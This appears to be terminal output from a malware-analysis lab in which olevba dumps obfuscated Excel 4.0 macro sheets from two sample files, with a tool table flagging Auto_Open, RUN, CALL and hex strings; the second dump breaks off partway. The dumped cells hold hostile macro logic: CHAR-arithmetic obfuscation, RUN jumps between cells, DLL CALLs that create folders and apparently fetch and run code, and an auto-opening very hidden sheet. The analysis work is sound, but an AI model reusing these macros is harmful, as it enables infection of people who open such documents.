' SOCWNEScLLxkLhtJ,CV1126,"",665.00000000000000000000
' SOCWNEScLLxkLhtJ,FD1128,"",98.00000000000000000000
' SOCWNEScLLxkLhtJ,FI1128,"",71.00000000000000000000
' SOCWNEScLLxkLhtJ,BO1131,CHAR(EY661-63),""
' SOCWNEScLLxkLhtJ,EB1134,"",654.00000000000000000000
' SOCWNEScLLxkLhtJ,GX1135,"",650.00000000000000000000
' SOCWNEScLLxkLhtJ,CK1136,RUN(JH1674),""
' SOCWNEScLLxkLhtJ,BM1139,CHAR(GC63-545),""
' SOCWNEScLLxkLhtJ,BM1140,RUN(IP439),""
' SOCWNEScLLxkLhtJ,JM1141,"",47.00000000000000000000
' SOCWNEScLLxkLhtJ,HQ1145,"",664.00000000000000000000
' SOCWNEScLLxkLhtJ,ID1151,CHAR(JM1120-545),""
' SOCWNEScLLxkLhtJ,ID1152,RUN(IQ1115),""
' SOCWNEScLLxkLhtJ,IN1152,RUN(BY426),""
' SOCWNEScLLxkLhtJ,CS1153,"",647.00000000000000000000
' SOCWNEScLLxkLhtJ,BL1155,"",623.00000000000000000000
' SOCWNEScLLxkLhtJ,Q1159,"",568.00000000000000000000
' SOCWNEScLLxkLhtJ,FX1159,CHAR(EB1134-545),""
' SOCWNEScLLxkLhtJ,FX1160,RUN(FA1255),""
' SOCWNEScLLxkLhtJ,BF1173,CHAR(EO1028-63),""
' SOCWNEScLLxkLhtJ,HL1175,"",591.00000000000000000000
' SOCWNEScLLxkLhtJ,HU1175,"CONCATENATE(CY48,IQ877,IX606,HD702,BM605,CX1951,FZ8,DL1043,FO745,EA1661,IH1770,GH1309,CZ376,FD188,BM717,BO1131,FR1912,ER523,GK117,BF1173,IN1116,IW1780,BQ1486,DW942,HG910,FT1268,HZ491,JN765,HU1670)",""
' SOCWNEScLLxkLhtJ,CZ1180,"",3.00000000000000000000
' SOCWNEScLLxkLhtJ,GG1185,RUN(CP702),""
' SOCWNEScLLxkLhtJ,EY1190,"",668.00000000000000000000
' SOCWNEScLLxkLhtJ,DQ1192,CHAR(HH62-500),""
' SOCWNEScLLxkLhtJ,S1198,"",665.00000000000000000000
' SOCWNEScLLxkLhtJ,HO1199,CHAR(FE1739-545),""
' SOCWNEScLLxkLhtJ,DN1200,"",570.00000000000000000000
' SOCWNEScLLxkLhtJ,HO1200,RUN(DL340),""
' SOCWNEScLLxkLhtJ,HX1202,CHAR(CQ1920-500),""
' SOCWNEScLLxkLhtJ,ES1203,"",50.00000000000000000000
' SOCWNEScLLxkLhtJ,CL1216,CHAR(GO1935-500),""
' SOCWNEScLLxkLhtJ,DL1217,RUN(BV1314),""
' SOCWNEScLLxkLhtJ,GL1217,"",85.00000000000000000000
' SOCWNEScLLxkLhtJ,GX1217,CHAR(HP1867-500),""
' SOCWNEScLLxkLhtJ,DK1219,"",599.00000000000000000000
' SOCWNEScLLxkLhtJ,HF1223,"",51.00000000000000000000
' SOCWNEScLLxkLhtJ,HD1231,"",725.00000000000000000000
' SOCWNEScLLxkLhtJ,H1234,"",15.00000000000000000000
' SOCWNEScLLxkLhtJ,DV1235,"",658.00000000000000000000
' SOCWNEScLLxkLhtJ,GU1236,RUN(BQ1843),""
' SOCWNEScLLxkLhtJ,BP1248,"",77.00000000000000000000
' SOCWNEScLLxkLhtJ,DV1250,"",79.00000000000000000000
' SOCWNEScLLxkLhtJ,I1254,"",603.00000000000000000000
' SOCWNEScLLxkLhtJ,JJ1254,"",163.00000000000000000000
' SOCWNEScLLxkLhtJ,FA1255,CHAR(DE1546-545),""
' SOCWNEScLLxkLhtJ,FA1256,RUN(DB1863),""
' SOCWNEScLLxkLhtJ,BN1258,CHAR(DN1200-500),""
' SOCWNEScLLxkLhtJ,DQ1261,CHAR(BB285-617),""
' SOCWNEScLLxkLhtJ,DH1263,CHAR(DE1400-500),""
' SOCWNEScLLxkLhtJ,FT1268,CHAR(IS108-63),""
' SOCWNEScLLxkLhtJ,IH1268,"",179.00000000000000000000
' SOCWNEScLLxkLhtJ,EZ1274,"",58.00000000000000000000
' SOCWNEScLLxkLhtJ,A1275,RUN(BQ1566),""
' SOCWNEScLLxkLhtJ,CW1279,RUN(FV1465),""
' SOCWNEScLLxkLhtJ,ID1280,"CONCATENATE(FK1575,CL1216,CH1623,BM1032,IL1989,HX1202,CC836,IL78,EY798,DQ1192,IC1356,DX930,IO1514,BN1258,CK1406,DP127,FZ1785,BA307)",""
' SOCWNEScLLxkLhtJ,GY1282,"",649.00000000000000000000
' SOCWNEScLLxkLhtJ,DI1284,RUN(FM1446),""
' SOCWNEScLLxkLhtJ,IB1284,CHAR(GJ1429-500),""
' SOCWNEScLLxkLhtJ,GY1285,"",74.00000000000000000000
' SOCWNEScLLxkLhtJ,J1286,CHAR(EW389-545),""
' SOCWNEScLLxkLhtJ,J1287,RUN(ID1151),""
' SOCWNEScLLxkLhtJ,BQ1287,"",81.00000000000000000000
' SOCWNEScLLxkLhtJ,HG1287,"",585.00000000000000000000
' SOCWNEScLLxkLhtJ,JB1288,"",605.00000000000000000000
' SOCWNEScLLxkLhtJ,IA1290,CHAR(HL377-617),""
' SOCWNEScLLxkLhtJ,GI1295,"",731.00000000000000000000
' SOCWNEScLLxkLhtJ,EB1299,"",601.00000000000000000000
' SOCWNEScLLxkLhtJ,BY1300,"",37.00000000000000000000
' SOCWNEScLLxkLhtJ,FA1302,"",88.00000000000000000000
' SOCWNEScLLxkLhtJ,JA1303,"",620.00000000000000000000
' SOCWNEScLLxkLhtJ,GH1304,"",69.00000000000000000000
' SOCWNEScLLxkLhtJ,CG1306,"",83.00000000000000000000
' SOCWNEScLLxkLhtJ,EK1306,RUN(DS1847),""
' SOCWNEScLLxkLhtJ,FE1306,CHAR(HM927-545),""
' SOCWNEScLLxkLhtJ,FE1307,RUN(BK1044),""
' SOCWNEScLLxkLhtJ,GH1309,CHAR(IR563-63),""
' SOCWNEScLLxkLhtJ,BV1314,RUN(GU1117),""
' SOCWNEScLLxkLhtJ,GT1320,"",93.00000000000000000000
' SOCWNEScLLxkLhtJ,EP1323,"",84.00000000000000000000
' SOCWNEScLLxkLhtJ,FS1323,"",28.00000000000000000000
' SOCWNEScLLxkLhtJ,HE1325,"",12.00000000000000000000
' SOCWNEScLLxkLhtJ,IK1331,"",34.00000000000000000000
' SOCWNEScLLxkLhtJ,HV1333,RUN(HE1786),""
' SOCWNEScLLxkLhtJ,EW1335,"CALL(R998,HA770,"JCJ","C:\jhbtqNj",0)",""
' SOCWNEScLLxkLhtJ,EW1336,RUN(GR1805),""
' SOCWNEScLLxkLhtJ,EW1337,"CALL(R998,HA770,"JCJ","C:\jhbtqNj\IOKVYnJ",0)",""
' SOCWNEScLLxkLhtJ,EW1338,"CALL(IX677,GI960,"JJCCJJ",0,CB54,I728,0,0)",""
' SOCWNEScLLxkLhtJ,EW1339,"CALL(CG987,IF1962,"JJCCCCJ",0,GS751,I728,,0,0)",""
' SOCWNEScLLxkLhtJ,EW1340,HALT(),""
' SOCWNEScLLxkLhtJ,ID1341,"",53.00000000000000000000
' SOCWNEScLLxkLhtJ,DH1344,CHAR(DP124-545),""
' SOCWNEScLLxkLhtJ,JI1344,"",96.00000000000000000000
' SOCWNEScLLxkLhtJ,DH1345,RUN(BW916),""
' SOCWNEScLLxkLhtJ,BX1350,"",47.00000000000000000000
' SOCWNEScLLxkLhtJ,DX1351,"",568.00000000000000000000
' SOCWNEScLLxkLhtJ,IC1356,CHAR(EI719-500),""
' SOCWNEScLLxkLhtJ,B1359,"",17.00000000000000000000
' SOCWNEScLLxkLhtJ,GC1360,CHAR(CS1153-545),""
' SOCWNEScLLxkLhtJ,GC1361,RUN(JB286),""
' SOCWNEScLLxkLhtJ,GS1365,"",97.00000000000000000000
' SOCWNEScLLxkLhtJ,BL1371,"",665.00000000000000000000
' SOCWNEScLLxkLhtJ,GB1377,CHAR(HU541-545),""
' SOCWNEScLLxkLhtJ,GB1378,RUN(DJ303),""
' SOCWNEScLLxkLhtJ,HG1381,"",85.00000000000000000000
' SOCWNEScLLxkLhtJ,BR1382,RUN(CX774),""
' SOCWNEScLLxkLhtJ,HM1385,"",45.00000000000000000000
' SOCWNEScLLxkLhtJ,GN1386,RUN(DP670),""
' SOCWNEScLLxkLhtJ,HJ1390,"",86.00000000000000000000
' SOCWNEScLLxkLhtJ,DE1398,RUN(DU1714),""
' SOCWNEScLLxkLhtJ,DE1400,"",567.00000000000000000000
' SOCWNEScLLxkLhtJ,CK1406,CHAR(JB1288-500),""
' SOCWNEScLLxkLhtJ,IX1412,RUN(GN1386),""
' SOCWNEScLLxkLhtJ,D1419,CHAR(EA925-500),""
' SOCWNEScLLxkLhtJ,GH1427,RUN(E819),""
' SOCWNEScLLxkLhtJ,GJ1429,"",608.00000000000000000000
' SOCWNEScLLxkLhtJ,DK1431,"",92.00000000000000000000
' SOCWNEScLLxkLhtJ,FD1431,"",96.00000000000000000000
' SOCWNEScLLxkLhtJ,K1434,RUN(HQ1069),""
' SOCWNEScLLxkLhtJ,FM1446,RUN(DL1217),""
' SOCWNEScLLxkLhtJ,Z1448,RUN(EE1701),""
' SOCWNEScLLxkLhtJ,FM1451,"",565.00000000000000000000
' SOCWNEScLLxkLhtJ,GU1456,"",83.00000000000000000000
' SOCWNEScLLxkLhtJ,CV1457,CHAR(GW1481-500),""
' SOCWNEScLLxkLhtJ,HN1461,CHAR(EA83-617),""
' SOCWNEScLLxkLhtJ,FV1465,RUN(BI33),""
' SOCWNEScLLxkLhtJ,FH1473,RUN(IQ1985),""
' SOCWNEScLLxkLhtJ,EB1477,"",725.00000000000000000000
' SOCWNEScLLxkLhtJ,GW1481,"",583.00000000000000000000
' SOCWNEScLLxkLhtJ,EL1483,"",99.00000000000000000000
' SOCWNEScLLxkLhtJ,BQ1486,CHAR(GS1800-63),""
' SOCWNEScLLxkLhtJ,EK1492,RUN(GG1185),""
' SOCWNEScLLxkLhtJ,EL1502,"",164.00000000000000000000
' SOCWNEScLLxkLhtJ,HB1503,"",7.00000000000000000000
' SOCWNEScLLxkLhtJ,HK1504,CHAR(FT447-617),""
' SOCWNEScLLxkLhtJ,EV1506,"",38.00000000000000000000
' SOCWNEScLLxkLhtJ,IO1514,CHAR(HB1628-500),""
' SOCWNEScLLxkLhtJ,BN1515,CHAR(C307-545),""
' SOCWNEScLLxkLhtJ,BN1516,RUN(EB881),""
' SOCWNEScLLxkLhtJ,CE1520,"",75.00000000000000000000
' SOCWNEScLLxkLhtJ,JI1522,RUN(BJ1716),""
' SOCWNEScLLxkLhtJ,DE1523,"",75.00000000000000000000
' SOCWNEScLLxkLhtJ,FR1525,RUN(DJ554),""
' SOCWNEScLLxkLhtJ,IT1529,"",604.00000000000000000000
' SOCWNEScLLxkLhtJ,BV1544,"",37.00000000000000000000
' SOCWNEScLLxkLhtJ,ET1544,"",611.00000000000000000000
' SOCWNEScLLxkLhtJ,DE1546,"",667.00000000000000000000
' SOCWNEScLLxkLhtJ,IE1547,"",121.00000000000000000000
' SOCWNEScLLxkLhtJ,A1551,"",601.00000000000000000000
' SOCWNEScLLxkLhtJ,BR1554,"",26.00000000000000000000
' SOCWNEScLLxkLhtJ,IV1557,RUN(GB535),""
' SOCWNEScLLxkLhtJ,DI1561,"",46.00000000000000000000
' SOCWNEScLLxkLhtJ,BQ1566,RUN(GA465),""
' SOCWNEScLLxkLhtJ,GM1566,RUN(DF463),""
' SOCWNEScLLxkLhtJ,BF1571,"",155.00000000000000000000
' SOCWNEScLLxkLhtJ,EX1575,"",39.00000000000000000000
' SOCWNEScLLxkLhtJ,FK1575,CHAR(HG1287-500),""
' SOCWNEScLLxkLhtJ,FX1576,"",601.00000000000000000000
' SOCWNEScLLxkLhtJ,EO1580,CHAR(DJ1680-500),""
' SOCWNEScLLxkLhtJ,IC1580,"",26.00000000000000000000
' SOCWNEScLLxkLhtJ,T1582,CHAR(EY1190-617),""
' SOCWNEScLLxkLhtJ,JC1585,"",64.00000000000000000000
' SOCWNEScLLxkLhtJ,CU1586,CHAR(BA1624-500),""
' SOCWNEScLLxkLhtJ,DM1590,CHAR(GL219-500),""
' SOCWNEScLLxkLhtJ,JB1591,"",89.00000000000000000000
' SOCWNEScLLxkLhtJ,DZ1597,RUN(Z1448),""
' SOCWNEScLLxkLhtJ,HL1598,CHAR(BO62-545),""
' SOCWNEScLLxkLhtJ,HL1599,RUN(M1100),""
' SOCWNEScLLxkLhtJ,IB1606,CHAR(BK779-545),""
' SOCWNEScLLxkLhtJ,IB1607,RUN(HO1199),""
' SOCWNEScLLxkLhtJ,FE1608,"",17.00000000000000000000
' SOCWNEScLLxkLhtJ,GR1614,"",661.00000000000000000000
' SOCWNEScLLxkLhtJ,HV1617,CHAR(IV1006-500),""
' SOCWNEScLLxkLhtJ,CH1623,CHAR(ES751-500),""
' SOCWNEScLLxkLhtJ,JG1623,RUN(BW1848),""
' SOCWNEScLLxkLhtJ,BA1624,"",616.00000000000000000000
' SOCWNEScLLxkLhtJ,O1625,RUN(X951),""
' SOCWNEScLLxkLhtJ,HB1628,"",611.00000000000000000000
' SOCWNEScLLxkLhtJ,BR1633,"",601.00000000000000000000
' SOCWNEScLLxkLhtJ,IG1633,"",84.00000000000000000000
' SOCWNEScLLxkLhtJ,CD1639,"",616.00000000000000000000
' SOCWNEScLLxkLhtJ,HA1640,CHAR(BR1633-500),""
' SOCWNEScLLxkLhtJ,DN1644,CHAR(GI1295-617),""
' SOCWNEScLLxkLhtJ,GJ1648,"",18.00000000000000000000
' SOCWNEScLLxkLhtJ,C1650,"",61.00000000000000000000
' SOCWNEScLLxkLhtJ,P1654,"",700.00000000000000000000
' SOCWNEScLLxkLhtJ,CL1658,"",17.00000000000000000000
' SOCWNEScLLxkLhtJ,FD1660,RUN(GU1053),""
' SOCWNEScLLxkLhtJ,EA1661,CHAR(GS441-63),""
' SOCWNEScLLxkLhtJ,DH1669,"",84.00000000000000000000
' SOCWNEScLLxkLhtJ,HU1670,CHAR(CJ238-63),""
' SOCWNEScLLxkLhtJ,JH1674,RUN(JM1698),""
' SOCWNEScLLxkLhtJ,DM1676,"",53.00000000000000000000
' SOCWNEScLLxkLhtJ,GP1679,"",695.00000000000000000000
' SOCWNEScLLxkLhtJ,BZ1680,RUN(JI1522),""
' SOCWNEScLLxkLhtJ,DJ1680,"",616.00000000000000000000
' SOCWNEScLLxkLhtJ,IE1683,"",18.00000000000000000000
' SOCWNEScLLxkLhtJ,FO1687,RUN(EJ751),""
' SOCWNEScLLxkLhtJ,BV1696,RUN(GR443),""
' SOCWNEScLLxkLhtJ,FH1696,"",659.00000000000000000000
' SOCWNEScLLxkLhtJ,IT1696,"",667.00000000000000000000
' SOCWNEScLLxkLhtJ,JM1698,RUN(EH11),""
' SOCWNEScLLxkLhtJ,EE1701,RUN(CK1136),""
' SOCWNEScLLxkLhtJ,Z1703,"",611.00000000000000000000
' SOCWNEScLLxkLhtJ,DU1714,RUN(BB844),""
' SOCWNEScLLxkLhtJ,CD1715,"",167.00000000000000000000
' SOCWNEScLLxkLhtJ,BJ1716,RUN(BK568),""
' SOCWNEScLLxkLhtJ,DS1722,"",614.00000000000000000000
' SOCWNEScLLxkLhtJ,JO1727,"",693.00000000000000000000
' SOCWNEScLLxkLhtJ,P1730,RUN(IV1557),""
' SOCWNEScLLxkLhtJ,BV1738,CHAR(BQ914-617),""
' SOCWNEScLLxkLhtJ,FE1739,"",616.00000000000000000000
' SOCWNEScLLxkLhtJ,CV1741,RUN(GA643),""
' SOCWNEScLLxkLhtJ,BQ1742,"",41.00000000000000000000
' SOCWNEScLLxkLhtJ,HD1751,CHAR(IT1529-500),""
' SOCWNEScLLxkLhtJ,HV1759,CHAR(BL1371-545),""
' SOCWNEScLLxkLhtJ,HV1760,RUN(JA688),""
' SOCWNEScLLxkLhtJ,IH1770,CHAR(FU939-63),""
' SOCWNEScLLxkLhtJ,G1772,"",169.00000000000000000000
' SOCWNEScLLxkLhtJ,IW1775,"",69.00000000000000000000
' SOCWNEScLLxkLhtJ,IW1780,CHAR(JJ1254-63),""
' SOCWNEScLLxkLhtJ,W1781,CHAR(DS1722-500),""
' SOCWNEScLLxkLhtJ,BW1781,"",93.00000000000000000000
' SOCWNEScLLxkLhtJ,FZ1785,CHAR(JF360-500),""
' SOCWNEScLLxkLhtJ,HE1786,RUN(BJ790),""
' SOCWNEScLLxkLhtJ,IL1788,"",95.00000000000000000000
' SOCWNEScLLxkLhtJ,BR1789,"",592.00000000000000000000
' SOCWNEScLLxkLhtJ,EQ1792,CHAR(HL1175-545),""
' SOCWNEScLLxkLhtJ,EQ1793,RUN(BM1139),""
' SOCWNEScLLxkLhtJ,FE1793,"CONCATENATE(CV1457,HD1751,E1800,HE207,IB1284,BY487,EX506,DV1074,HU24,FG1949,JC730,GX1217,BE480)",""
' SOCWNEScLLxkLhtJ,E1800,CHAR(EB1299-500),""
' SOCWNEScLLxkLhtJ,BS1800,"",41.00000000000000000000
' SOCWNEScLLxkLhtJ,GS1800,"",152.00000000000000000000
' SOCWNEScLLxkLhtJ,GR1805,CHAR(GY1282-545),""
' SOCWNEScLLxkLhtJ,BT1806,CHAR(Z1703-500),""
' SOCWNEScLLxkLhtJ,GR1806,RUN(FK266),""
' SOCWNEScLLxkLhtJ,FR1808,"",74.00000000000000000000
' SOCWNEScLLxkLhtJ,DF1810,"",69.00000000000000000000
' SOCWNEScLLxkLhtJ,BV1812,"",608.00000000000000000000
' SOCWNEScLLxkLhtJ,EE1813,"",70.00000000000000000000
' SOCWNEScLLxkLhtJ,GC1813,RUN(EK1306),""
' SOCWNEScLLxkLhtJ,CK1814,RUN(A1275),""
' SOCWNEScLLxkLhtJ,FW1814,"",138.00000000000000000000
' SOCWNEScLLxkLhtJ,EC1816,"",53.00000000000000000000
' SOCWNEScLLxkLhtJ,HP1817,"",96.00000000000000000000
' SOCWNEScLLxkLhtJ,D1824,"",696.00000000000000000000
' SOCWNEScLLxkLhtJ,CI1830,RUN(K1434),""
' SOCWNEScLLxkLhtJ,GF1833,CHAR(GQ144-545),""
' SOCWNEScLLxkLhtJ,GF1834,RUN(JI1878),""
' SOCWNEScLLxkLhtJ,DN1841,"",667.00000000000000000000
' SOCWNEScLLxkLhtJ,BQ1843,RUN(HC707),""
' SOCWNEScLLxkLhtJ,DS1847,RUN(BZ1680),""
' SOCWNEScLLxkLhtJ,BW1848,RUN(EK1492),""
' SOCWNEScLLxkLhtJ,HZ1848,"",48.00000000000000000000
' SOCWNEScLLxkLhtJ,DS1849,RUN(GN249),""
' SOCWNEScLLxkLhtJ,IJ1849,"",27.00000000000000000000
' SOCWNEScLLxkLhtJ,DE1857,"",3.00000000000000000000
' SOCWNEScLLxkLhtJ,CW1860,RUN(FK740),""
' SOCWNEScLLxkLhtJ,IA1860,"CONCATENATE(DM1590,JJ760,CE564,IY1028)",""
' SOCWNEScLLxkLhtJ,CN1863,"",71.00000000000000000000
' SOCWNEScLLxkLhtJ,DB1863,CHAR(GJ349-545),""
' SOCWNEScLLxkLhtJ,DL1863,CHAR(GY190-617),""
' SOCWNEScLLxkLhtJ,DB1864,RUN(EH170),""
' SOCWNEScLLxkLhtJ,DP1867,RUN(FN893),""
' SOCWNEScLLxkLhtJ,HP1867,"",601.00000000000000000000
' SOCWNEScLLxkLhtJ,HW1867,"",37.00000000000000000000
' SOCWNEScLLxkLhtJ,JJ1869,RUN(FH1473),""
' SOCWNEScLLxkLhtJ,HM1871,"",64.00000000000000000000
' SOCWNEScLLxkLhtJ,CK1876,RUN(HC1089),""
' SOCWNEScLLxkLhtJ,JI1878,CHAR(HQ1145-545),""
' SOCWNEScLLxkLhtJ,JI1879,RUN(CF248),""
' SOCWNEScLLxkLhtJ,CN1899,"",87.00000000000000000000
' SOCWNEScLLxkLhtJ,CT1905,"",64.00000000000000000000
' SOCWNEScLLxkLhtJ,C1912,CHAR(S1198-545),""
' SOCWNEScLLxkLhtJ,CR1912,"",611.00000000000000000000
' SOCWNEScLLxkLhtJ,FR1912,CHAR(HA119-63),""
' SOCWNEScLLxkLhtJ,C1913,RUN(FX1159),""
' SOCWNEScLLxkLhtJ,E1913,"",15.00000000000000000000
' SOCWNEScLLxkLhtJ,GH1915,RUN(GC1813),""
' SOCWNEScLLxkLhtJ,CQ1920,"",619.00000000000000000000
' SOCWNEScLLxkLhtJ,HV1922,"",4.00000000000000000000
' SOCWNEScLLxkLhtJ,BD1924,"",83.00000000000000000000
' SOCWNEScLLxkLhtJ,GO1935,"",582.00000000000000000000
' SOCWNEScLLxkLhtJ,IS1936,RUN(IX938),""
' SOCWNEScLLxkLhtJ,N1937,RUN(IR1977),""
' SOCWNEScLLxkLhtJ,FG1949,CHAR(HD905-500),""
' SOCWNEScLLxkLhtJ,JF1950,"",48.00000000000000000000
' SOCWNEScLLxkLhtJ,CX1951,CHAR(DK699-63),""
' SOCWNEScLLxkLhtJ,FT1952,CHAR(DQ1022-545),""
' SOCWNEScLLxkLhtJ,GZ1952,"",694.00000000000000000000
' SOCWNEScLLxkLhtJ,FT1953,RUN(CL276),""
' SOCWNEScLLxkLhtJ,HJ1953,RUN(BR1382),""
' SOCWNEScLLxkLhtJ,BA1956,"",130.00000000000000000000
' SOCWNEScLLxkLhtJ,IF1962,CONCATENATE(FE1793),""
' SOCWNEScLLxkLhtJ,GS1966,"",96.00000000000000000000
' SOCWNEScLLxkLhtJ,IR1977,RUN(DE1398),""
' SOCWNEScLLxkLhtJ,X1980,RUN(D1072),""
' SOCWNEScLLxkLhtJ,GD1980,"",84.00000000000000000000
' SOCWNEScLLxkLhtJ,Z1984,CHAR(DV1235-545),""
' SOCWNEScLLxkLhtJ,Z1985,RUN(JD739),""
' SOCWNEScLLxkLhtJ,BH1985,"",89.00000000000000000000
' SOCWNEScLLxkLhtJ,IQ1985,RUN(DK637),""
' SOCWNEScLLxkLhtJ,GU1987,"",15.00000000000000000000
' SOCWNEScLLxkLhtJ,IL1989,CHAR(ET1544-500),""
' SOCWNEScLLxkLhtJ,BA1990,"",60.00000000000000000000
' SOCWNEScLLxkLhtJ,GT1991,"",699.00000000000000000000
' SOCWNEScLLxkLhtJ,GJ1996,"",61.00000000000000000000
' SOCWNEScLLxkLhtJ,E1997,RUN(IR412),""
+----------+--------------------+---------------------------------------------+
|Type      |Keyword             |Description                                  |
+----------+--------------------+---------------------------------------------+
|AutoExec  |Auto_Open           |Runs when the Excel Workbook is opened       |
|Suspicious|RUN                 |May run an executable file or a system       |
|          |                    |command                                      |
|Suspicious|CALL                |May call a DLL using Excel 4 Macros (XLM/XLF)|
|Suspicious|Hex Strings         |Hex-encoded strings were detected, may be    |
|          |                    |used to obfuscate strings (option --decode to|
|          |                    |see all)                                     |
|Suspicious|XLM macro           |XLM macro found. It may contain malicious    |
|          |                    |code                                         |
+----------+--------------------+---------------------------------------------+


┌──(kali㉿kali)-[~/Downloads/c38-xlm-macros]
└─$ olevba sample2-b5d469a07709b5ca6fee934b1e5e8e38.bin
olevba 0.60.1 on Python 3.11.9 - http://decalage.info/python/oletools
===============================================================================
FILE: sample2-b5d469a07709b5ca6fee934b1e5e8e38.bin
Type: OLE
-------------------------------------------------------------------------------
VBA MACRO xlm_macro.txt
in file: xlm_macro - OLE stream: 'xlm_macro'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
' 0085     14 BOUNDSHEET : Sheet Information - worksheet or dialog sheet, visible - Sheet
' 0085     18 BOUNDSHEET : Sheet Information - Excel 4.0 macro sheet, very hidden - CSHykdYHv
' 0018     29 LABEL : Cell Value, String Constant - _xlfn.CONCAT hidden len=2 ptgErr  *INCOMPLETE FORMULA PARSING* Remaining, unparsed expression: b'\x1d'
' 0018     23 LABEL : Cell Value, String Constant - built-in-name 1 Auto_Open len=7 ptgRef3d Sheet!J727
' 002a      2 PRINTHEADERS : Print Row/Column Labels
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 002a      2 PRINTHEADERS : Print Row/Column Labels
' Sheet,Reference,Formula,Value
' CSHykdYHv,A1,CHAR(61),""
' CSHykdYHv,B1,[],""
' CSHykdYHv,C1,[],""
' CSHykdYHv,D1,[],""
' CSHykdYHv,E1,[],""
' CSHykdYHv,F1,CHAR(61),""
' CSHykdYHv,G1,[],""
' CSHykdYHv,H1,CHAR(61),""
' CSHykdYHv,I1,[],""
' CSHykdYHv,J1,"FORMULA(A1&A2&A4&A5&A6&A7&A8&A9&A11&A12&A13&A14&A15&A16&A17&A18&A19&A21&A22&A23&A24&A25&A26&A28&A29&A30&A31&A32&A33&A34&A35&A36&A37&A38&A39&A40&A41&A42&A43&A44&A45,K2)",""
' CSHykdYHv,A2,CHAR(73),""
' CSHykdYHv,B2,CHAR(73),""
' CSHykdYHv,C2,CHAR(73),""
' CSHykdYHv,D2,CHAR(73),""
' CSHykdYHv,E2,CHAR(73),""
' CSHykdYHv,F2,CHAR(67),""
' CSHykdYHv,G2,CHAR(65),""
' CSHykdYHv,H2,CHAR(67),""
' CSHykdYHv,I2,CHAR(67),""
' CSHykdYHv,J2,"FORMULA(B1&B2&B4&B5&B6&B7&B8&B9&B11&B12&B13&B14&B15&B16&B17&B18&B19&B21&B22&B23&B24&B25&B26&B28&B29&B30&B31&B32&B33&B34&B35&B36&B37&B38&B39&B40&B41&B42&B43&B44&B45,K4)",""
' CSHykdYHv,A3,CHAR(70),""
' CSHykdYHv,B3,CHAR(70),""
' CSHykdYHv,C3,CHAR(70),""
' CSHykdYHv,D3,CHAR(70),""
' CSHykdYHv,E3,CHAR(70),""
' CSHykdYHv,F3,CHAR(70),""
' CSHykdYHv,G3,CHAR(70),""
' CSHykdYHv,H3,CHAR(70),""
' CSHykdYHv,I3,CHAR(70),""
' CSHykdYHv,A4,CHAR(70),""
' CSHykdYHv,B4,CHAR(70),""
' CSHykdYHv,C4,CHAR(70),""
' CSHykdYHv,D4,CHAR(70),""
' CSHykdYHv,E4,CHAR(70),""
' CSHykdYHv,F4,CHAR(65),""
' CSHykdYHv,G4,CHAR(76),""
' CSHykdYHv,H4,CHAR(65),""
' CSHykdYHv,I4,CHAR(76),""
' CSHykdYHv,J4,"FORMULA(C1&C2&C4&C5&C6&C7&C8&C9&C11&C12&C13&C14&C15&C16&C17&C18&C19&C21&C22&C23&C24&C25&C26&C28&C29&C30&C31&C32&C33&C34&C35&C36&C37&C38&C39,K5)",""
' CSHykdYHv,A5,CHAR(40),""
' CSHykdYHv,B5,CHAR(40),""
' CSHykdYHv,C5,CHAR(40),""
' CSHykdYHv,D5,CHAR(40),""
' CSHykdYHv,E5,CHAR(40),""
' CSHykdYHv,F5,CHAR(76),""
' CSHykdYHv,G5,CHAR(69),""
' CSHykdYHv,H5,CHAR(76),""
' CSHykdYHv,I5,CHAR(79),""
' CSHykdYHv,J5,"FORMULA(D1&D2&D4&D5&D6&D7&D8&D9&D11&D12&D13&D14&D15&D16&D17&D18&D19&D21&D22&D23&D24&D25&D26&D28&D29&D30&D31&D32&D33&D34&D35&D36&D37&D38&D39,K6)",""
' CSHykdYHv,A6,CHAR(71),""
' CSHykdYHv,B6,CHAR(71),""
' CSHykdYHv,C6,CHAR(71),""
' CSHykdYHv,D6,CHAR(71),""
' CSHykdYHv,E6,CHAR(73),""
' CSHykdYHv,F6,CHAR(76)&CHAR(40),""
' CSHykdYHv,G6,CHAR(82),""
' CSHykdYHv,H6,CHAR(76),""
' CSHykdYHv,I6,CHAR(83),""
' CSHykdYHv,J6,"FORMULA(E1&E2&E4&E5&E6&E7&E8&E9&E11&E12&E13&E14&E15&E16&E17&E18&E19&E21&E22&E23&E24&E25&E26&E28&E29&E30&E31&E32&E33&E34&E35&E36&E37&E38&E39&E40&E41&E42&E43&E44&E45&E46&E48&E49&E50&E52&E53&E54&E55&E56&E57&E59&E60&E61&E62&E63&E64&E65&E66&E67&E68&E69&E70,K7)",""
' CSHykdYHv,A7,CHAR(69),""
' CSHykdYHv,B7,CHAR(69),""
' CSHykdYHv,C7,CHAR(69),""
' CSHykdYHv,D7,CHAR(69),""
' CSHykdYHv,E7,CHAR(83),""
' CSHykdYHv,F7,CHAR(34),""
' CSHykdYHv,G7,CHAR(84),""
' CSHykdYHv,H7,CHAR(40)&CHAR(34),""
' CSHykdYHv,I7,CHAR(69),""
' CSHykdYHv,J7,"FORMULA(F1&F2&F4&F5&F6&F7&F8&F9&F11&F12&F13&F14&F15&F16&F17&F18&F19&F21&F22&F23&F24&F25&F26&F28&F29&F30&F31&F32&F33&F34&F35&F36&F37&F38&F39&F40&F41&F42&F43&F44&F45&F46&F48&F49&F50&F52&F53&F54&F55&F56&F57&F59&F60&F61&F62&F63&F64&F65&F66&F67&F68&F69&F70&F71&F72&F73&F74&F75&F76&F77&F78&F79&F80&F81&F82&F83&F84&F85&F86&F87&F88&F89&F90&F91&F92&F93&F94&F95&F96&F97&F98&F99&F100&F101&F102&F103&F104&F105&F106&F107&F108&F109&F110&F111&F112&F113&F114&F115&F116&F117&F118&F119&F120&F121&F122&F123,K8)",""
' CSHykdYHv,A8,CHAR(84),""
' CSHykdYHv,B8,CHAR(84),""
' CSHykdYHv,C8,CHAR(84),""
' CSHykdYHv,D8,CHAR(84),""
' CSHykdYHv,E8,CHAR(78),""
' CSHykdYHv,F8,CHAR(117),""
' CSHykdYHv,G8,CHAR(40),""
' CSHykdYHv,H8,CHAR(83),""
' CSHykdYHv,I8,CHAR(40),""
